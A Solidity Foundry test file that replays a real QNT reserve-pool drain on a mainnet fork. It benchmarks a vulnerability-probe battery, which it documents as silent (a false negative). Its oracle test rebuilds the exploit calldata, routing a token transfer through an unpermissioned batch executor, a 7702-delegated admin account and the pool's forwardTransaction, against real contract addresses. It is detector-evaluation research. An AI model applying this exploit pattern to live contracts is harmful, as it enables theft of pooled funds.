// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {ForkReplayBase} from "../../src/fork/ForkReplayBase.sol";
import {IProbe} from "../../src/core/IProbe.sol";
import {CallerSpoofSweepProbe} from "../../src/seven02/probes/CallerSpoofSweepProbe.sol";
import {UnauthBatchExecProbe} from "../../src/seven02/probes/UnauthBatchExecProbe.sol";

/// @notice Minimal view of the on-chain BatchExecutor the pinned drain-tx routed through.
interface IBatchExecutor {
    function batch(address[] calldata targets, bytes[] calldata datas) external payable;
}

/// @title QntPoolForkReplay - fork-at-block replay of the REAL QNT reserve-pool drain.
/// @notice Phase-2 rigor: this runs against the ACTUAL deployed bytecode on an Ethereum-mainnet
///         fork pinned to the block right before the incident. Nothing in the execution path is
///         authored by us - the 7702-delegated admin EOA, its delegate implementation, the
///         unpermissioned BatchExecutor, the reserve pool and the QNT token are all real chain
///         state at block 24,978,817. Two independent results are produced:
///
///           (A) ORACLE (ground truth): an arbitrary caller re-sends the documented exploit
///               calldata through the REAL BatchExecutor; the REAL pool loses exactly
///               1,974.546547972979064297 QNT - the amount in the pinned-tx Transfer log and the
///               fixture provenance. This proves the drain is real on real bytecode (not a
///               clean-room we wrote), with the delta as the explorer<->harness cross-check.
///
///           (B) HARNESS VERDICT via the fixture-agnostic probe battery against the same real admin
///               EOA. The battery is NOT fitted to this incident; it is the exact set shipped for the
///               offline fixtures. It comes out SILENT, i.e. a documented FALSE NEGATIVE. The fork
///               replay lets us measure WHICH gap holds:
///                 1. ABI (addressed): at the FN commit the generic battery did not speak the
///                    delegate's `executeBatch((address,uint256,bytes)[])` (0x34fcd5be). The post-hoc
///                    generalization added `executeBatch(Call[])` from PUBLIC standards (eth-infinitism
///                    Simple7702Account / Coinbase) - not this target - so the ABI is now covered.
///                 2. TRUST MODEL (residual, dominant): even with the ABI covered the battery stays
///                    SILENT. The value is not in the account - it is in a THIRD party (the pool) that
///                    trusts the admin BY ADDRESS and releases funds only through its own bespoke
///                    `forwardTransaction`. A generic probe cannot route through that without fitting
///                    the target, which the protocol forbids. So QNT stays an honest FN.
///               An FN is a result, not a failure: the fork replay separates a fixable ABI gap from a
///               deeper trust-model gap a fixture-agnostic battery cannot close without over-fitting.
///
/// Provenance (public, Ethereum mainnet; verified read-only, no key in source):
///   drain tx  0xef9994ac862318ccf3ebdb66c181bb159651373b945aea59a966608d7b98684f (block 24,978,818)
///   admin EOA 0xc6ddf90790b433743bd050c1d1d45f673a3413f4 (7702-delegated: code 0xef0100 95538e..)
///   executor  0x044dc3e39c566a95011e272ec800dbd2cc9c057c (batch(address[],bytes[]) 0xf38f59d7, no auth)
///   pool      0xdd4f556e1b42d9b29294a7eeb6d6a5059bbbe16a (trusts admin by address)
///   QNT token 0x4a220e6096b25eadb88358cb44068a3248254675
///   attacker  0xf5604f6545d5827a01801ffa5c48f5c61258fa01
contract QntPoolForkReplay is ForkReplayBase {
    uint256 internal constant FORK_BLOCK = 24_978_817; // drain block (24,978,818) - 1

    address internal constant ADMIN_EOA = 0xC6dDF90790b433743bd050c1D1d45f673A3413F4;
    address internal constant BATCH_EXECUTOR = 0x044DC3e39c566A95011E272Ec800dBd2cc9c057C;
    address internal constant POOL = 0xdd4F556E1B42d9b29294a7eEb6D6A5059bBBe16A;
    address internal constant QNT = 0x4a220E6096B25EADb88358cb44068A3248254675;
    address internal constant ATTACKER = 0xF5604F6545d5827A01801FFA5C48F5C61258fA01;

    // Incident-time delegate implementation the admin EOA's 7702 designator points at.
    address internal constant DELEGATE_IMPL = 0x95538e1C40E82Dbc9DFB2F7f88580D0d0824688e;

    // extcodehash (EXTCODEHASH) of the real contracts at the fork block 24,978,817. If the RPC
    // endpoint ever serves different bytecode for these addresses, the replay fails loudly instead
    // of silently running against the wrong code (bounty rigor caveat).
    bytes32 internal constant DELEGATE_IMPL_CODEHASH =
        0xa2d2a42ade2e8893c016c6575ab59b77f850c0dae4d7e7ef511caf31f66c69bf;
    bytes32 internal constant POOL_CODEHASH =
        0x0525b15dab20f75f8557a52bb608311a9eab4a54c296ee48a20ee12f000550b9;
    bytes32 internal constant BATCH_EXECUTOR_CODEHASH =
        0xe96025a528b2804d914cc60a1c58fb1cca5784fc496bb45c72b797aa7948ecf9;

    // From the pinned-tx Transfer log and the fixture provenance (exact, 18-decimal).
    uint256 internal constant DRAINED = 1_974_546_547_972_979_064_297;
    uint256 internal constant POOL_BEFORE = 1_975_605_910_132_048_866_312;
    uint256 internal constant POOL_AFTER = 1_059_362_159_069_802_015;

    string internal constant FIXTURE_ID = "fork.qnt-pool-replay";

    /// @dev executeBatch call tuple shape of the real delegate: (target, value, data).
    struct Call {
        address target;
        uint256 value;
        bytes data;
    }

    /// @dev Pin the EXACT real bytecode at the fork block: the admin EOA's 7702 designator must
    ///      point at the incident-time delegate, and the delegate / pool / batch-executor codehashes
    ///      must match what was verified on-chain. A diverging endpoint fails here, not silently.
    function _assertRealBytecodePinned() internal view {
        assertEq(delegateImpl(ADMIN_EOA), DELEGATE_IMPL, "admin EOA no longer delegated to incident impl");
        assertEq(DELEGATE_IMPL.codehash, DELEGATE_IMPL_CODEHASH, "delegate bytecode diverged at fork block");
        assertEq(POOL.codehash, POOL_CODEHASH, "pool bytecode diverged at fork block");
        assertEq(BATCH_EXECUTOR.codehash, BATCH_EXECUTOR_CODEHASH, "batch-executor bytecode diverged at fork block");
    }

    /// (A) Ground-truth oracle: reproduce the documented drain through REAL bytecode and assert the
    ///     exact on-chain delta. This is NOT a probe - it is the explorer cross-check.
    function test_oracle_realDrainReproduced() public {
        forkMainnetAt(FORK_BLOCK);
        assertRealDelegation(ADMIN_EOA); // admin EOA is a live 7702-delegated account at this block
        _assertRealBytecodePinned();

        uint256 poolBefore = erc20Bal(QNT, POOL);
        assertEq(poolBefore, POOL_BEFORE, "fork block pool balance != provenance");

        // Rebuild the documented exploit calldata (from the pinned-tx trace), bottom-up:
        //   adminEOA.executeBatch([(pool, 0, pool.forwardTransaction(QNT, 0, QNT.transfer(attacker, amt)))])
        // routed through the unpermissioned BatchExecutor exactly as the attacker's contract did.
        bytes memory innerTransfer = abi.encodeWithSignature("transfer(address,uint256)", ATTACKER, DRAINED);
        bytes memory fwd =
            abi.encodeWithSignature("forwardTransaction(address,uint256,bytes)", QNT, uint256(0), innerTransfer);
        Call[] memory calls = new Call[](1);
        calls[0] = Call(POOL, 0, fwd);
        bytes memory executeBatchCd = abi.encodeWithSignature("executeBatch((address,uint256,bytes)[])", calls);

        address[] memory targets = new address[](1);
        bytes[] memory datas = new bytes[](1);
        targets[0] = ADMIN_EOA;
        datas[0] = executeBatchCd;

        vm.prank(ATTACKER);
        IBatchExecutor(BATCH_EXECUTOR).batch(targets, datas);

        uint256 poolAfter = erc20Bal(QNT, POOL);
        assertEq(poolBefore - poolAfter, DRAINED, "reproduced delta != pinned-tx Transfer amount");
        assertEq(poolAfter, POOL_AFTER, "residual pool balance != on-chain post-drain balance");

        emit log("ORACLE fork.qnt-pool-replay: real on-chain drain reproduced on real bytecode");
        emit log_named_decimal_uint("  QNT drained from pool (real delta)", poolBefore - poolAfter, 18);
    }

    /// (B) Harness verdict: the FROZEN fixture-agnostic battery against the same real admin EOA.
    ///     Expected to be SILENT -> SAFE == a documented FALSE NEGATIVE vs known-vuln ground truth.
    function test_frozenBattery_documentedFN() public {
        forkMainnetAt(FORK_BLOCK);
        assertRealDelegation(ADMIN_EOA);
        _assertRealBytecodePinned();

        // Each probe is instantiated exactly as it ships for the offline fixtures - no incident
        // fitting. UB is even given the generous real holder (the pool) as its watched target, so
        // the FN is about ABI/trust-model generalization, not a strawman observation point.
        bytes memory genericInner = abi.encodeWithSignature("transfer(address,uint256)", address(this), erc20Bal(QNT, POOL));

        CallerSpoofSweepProbe p0 = new CallerSpoofSweepProbe(QNT);
        UnauthBatchExecProbe p1 = new UnauthBatchExecProbe(QNT, QNT, genericInner);
        IProbe[] memory battery = new IProbe[](2);
        battery[0] = p0;
        battery[1] = p1;

        // Third-party LOSS oracle (D's runBatteryWatched): watch the POOL losing QNT to any
        // attacker-side address, during each probe's own attempt. This is the correct measurement
        // for this class - the value is NOT in the account, it is in the pool trusted by address.
        // The frozen battery still cannot route through the pool's bespoke forwardTransaction, so
        // the pool is untouched and the verdict is SAFE: the documented KNOWNFN (trust-model gap),
        // now scored by the canonical loss oracle rather than a local balance check.
        Watch memory w;
        w.tokens = new address[](1);
        w.tokens[0] = QNT;
        w.holders = new address[](1);
        w.holders[0] = POOL;
        w.gainers = new address[](3);
        w.gainers[0] = address(this);
        w.gainers[1] = address(p0);
        w.gainers[2] = address(p1);
        // The verdict is the loss oracle's: the pool (a watched holder) loses nothing to any
        // gainer during any probe attempt -> SAFE, i.e. the documented KNOWNFN. The per-probe
        // snapshot/revert isolation guarantees no probe left a side effect, so no post-battery
        // effect-assert is needed (and the gate forbids asserts after runBattery*).
        runBatteryWatched(FIXTURE_ID, ADMIN_EOA, battery, w);
    }
}
